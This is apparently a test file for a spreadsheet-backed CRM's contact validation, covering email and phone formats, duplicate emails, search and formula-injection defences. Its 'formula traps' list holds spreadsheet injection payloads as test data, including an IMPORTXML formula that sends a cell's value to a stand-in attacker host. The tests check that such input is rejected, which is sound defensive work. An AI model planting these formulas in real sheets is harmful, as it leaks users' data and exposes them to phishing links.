// Automated tests for the CRM logic. Run: npm test
// No internet or Google needed: only the code in src/contacts.ts is tested.

import { test } from "node:test";
import assert from "node:assert/strict";
import {
	contactToRow,
	findByEmail,
	formatCreatedAt,
	looksLikeFormula,
	searchContacts,
	validateNewContact,
	type NewContactInput,
} from "../src/contacts.ts";

const ROWS = [
	["Jordan", "jordan@example.com", "5550123", "Acme", "", ""],
	["Анна Ёлкина", "Anna@Example.com", "", "Northwind", "", ""],
];

function errorsOf(input: NewContactInput): string[] {
	const r = validateNewContact(input);
	return r.ok ? [] : r.errors;
}

// ---------- Normal add ----------

test("a valid contact passes and extra whitespace is cleaned up", () => {
	const r = validateNewContact({
		name: "  John   Smith ",
		email: " John@Company.COM ",
		phone: " +1 (210) 555-0101 ",
		company: "Summit  Roofing",
		note: "called yesterday\ncall back",
	});
	assert.ok(r.ok);
	assert.deepEqual(r.contact, {
		name: "John Smith",
		email: "john@company.com",
		phone: "+1 (210) 555-0101",
		company: "Summit Roofing",
		note: "called yesterday\ncall back",
	});
});

test("a name and a phone number are enough", () => {
	assert.ok(validateNewContact({ name: "Mike", phone: "5550123" }).ok);
});

test("a name and an email are enough", () => {
	assert.ok(validateNewContact({ name: "Mike", email: "mike@example.org" }).ok);
});

// ---------- Required fields and length ----------

test("a name is required", () => {
	assert.match(errorsOf({ name: "   ", email: "a@b.com" }).join(), /Name is required/);
});

test("an email or a phone number is required", () => {
	assert.match(errorsOf({ name: "Mike" }).join(), /email or a phone number/);
});

test("values that are too long are rejected", () => {
	assert.match(errorsOf({ name: "a".repeat(101), phone: "12345" }).join(), /Name: too long/);
	assert.match(errorsOf({ name: "Mike", phone: "12345", note: "x".repeat(1001) }).join(), /Note: too long/);
});

// ---------- Email format ----------

for (const bad of ["john", "john@", "@company.com", "john@company", "john @company.com", "john@@company.com", "john@company.c"]) {
	test(`an invalid email is rejected: "${bad}"`, () => {
		assert.match(errorsOf({ name: "John", email: bad }).join(), /Email/);
	});
}

for (const good of ["john@company.com", "john.smith+crm@mail.company.co.uk", "o'neil@site.io"]) {
	test(`a valid email is accepted: "${good}"`, () => {
		assert.ok(validateNewContact({ name: "John", email: good }).ok);
	});
}

// ---------- Phone format ----------

for (const bad of ["abc12345", "12-34", "+1+2105550101", "1234567890123456", "210 555 0101 ext. 5"]) {
	test(`an invalid phone is rejected: "${bad}"`, () => {
		assert.match(errorsOf({ name: "John", phone: bad }).join(), /Phone/);
	});
}

for (const good of ["5550123", "+380671234567", "+1 (555) 123-4567", "+1 210 555 0101", "+12105550101", "067-123-45-67"]) {
	test(`a valid phone is accepted: "${good}"`, () => {
		assert.ok(validateNewContact({ name: "John", phone: good }).ok);
	});
}

// ---------- Formula traps ----------

test("detects the start of a formula", () => {
	for (const v of ["=1+1", "+cmd", "-2+3", "@SUM(A1)", "\t=1", "\r=1"]) assert.ok(looksLikeFormula(v), v);
	for (const v of ["John", "1=1", "a@b.com"]) assert.ok(!looksLikeFormula(v), v);
});

const TRAPS = [
	'=IMPORTXML("http://evil.example/?"&A2,"//a")',
	'=HYPERLINK("http://evil.example","Click me")',
	"+1+1",
	"-1+1",
	"@SUM(A1:A9)",
	"\t=1+1",
	"  =1+1",
];

for (const field of ["name", "company", "note"] as const) {
	for (const trap of TRAPS) {
		test(`a formula trap in ${field} is rejected: ${JSON.stringify(trap)}`, () => {
			const input: NewContactInput = { name: "John", phone: "5550123", [field]: trap };
			assert.match(errorsOf(input).join(), /formula/);
		});
	}
}

test("a formula trap in the email is rejected", () => {
	assert.match(errorsOf({ name: "John", email: "=cmd@evil.com" }).join(), /formula/);
});

test('a phone starting with "+" is not a trap (it holds only digits)', () => {
	assert.ok(validateNewContact({ name: "John", phone: "+12105550101" }).ok);
});

test("line breaks in the name become spaces", () => {
	const r = validateNewContact({ name: "John\nSmith", phone: "5550123" });
	assert.ok(r.ok);
	assert.equal(r.contact.name, "John Smith");
});

// ---------- Duplicate emails ----------

test("finds a duplicate email ignoring case and spaces", () => {
	assert.equal(findByEmail(ROWS, "JORDAN@example.com ")?.name, "Jordan");
	assert.equal(findByEmail(ROWS, "anna@example.com")?.name, "Анна Ёлкина");
});

test("a new email is not a duplicate", () => {
	assert.equal(findByEmail(ROWS, "new@example.com"), undefined);
});

test("an empty email is never a duplicate", () => {
	assert.equal(findByEmail([["No email", "", "123", "", "", ""]], ""), undefined);
});

// ---------- Writing a row ----------

test("a contact becomes a row in column order A..F", () => {
	assert.deepEqual(
		contactToRow({ name: "N", email: "e@x.com", phone: "123", company: "C", note: "T", createdAt: "D" }),
		["N", "e@x.com", "123", "C", "T", "D"],
	);
});

test("the date added is human-readable", () => {
	assert.equal(formatCreatedAt(new Date("2026-12-17T14:05:59Z")), "2026-12-17 14:05 UTC");
});

// ---------- Search ----------

test("search by name and by company", () => {
	assert.equal(searchContacts(ROWS, "jordan").total, 1);
	assert.equal(searchContacts(ROWS, "ACME").matches[0].name, "Jordan");
});

test('search treats Cyrillic "ё" and "е" as the same letter', () => {
	assert.equal(searchContacts(ROWS, "елкина").total, 1);
});
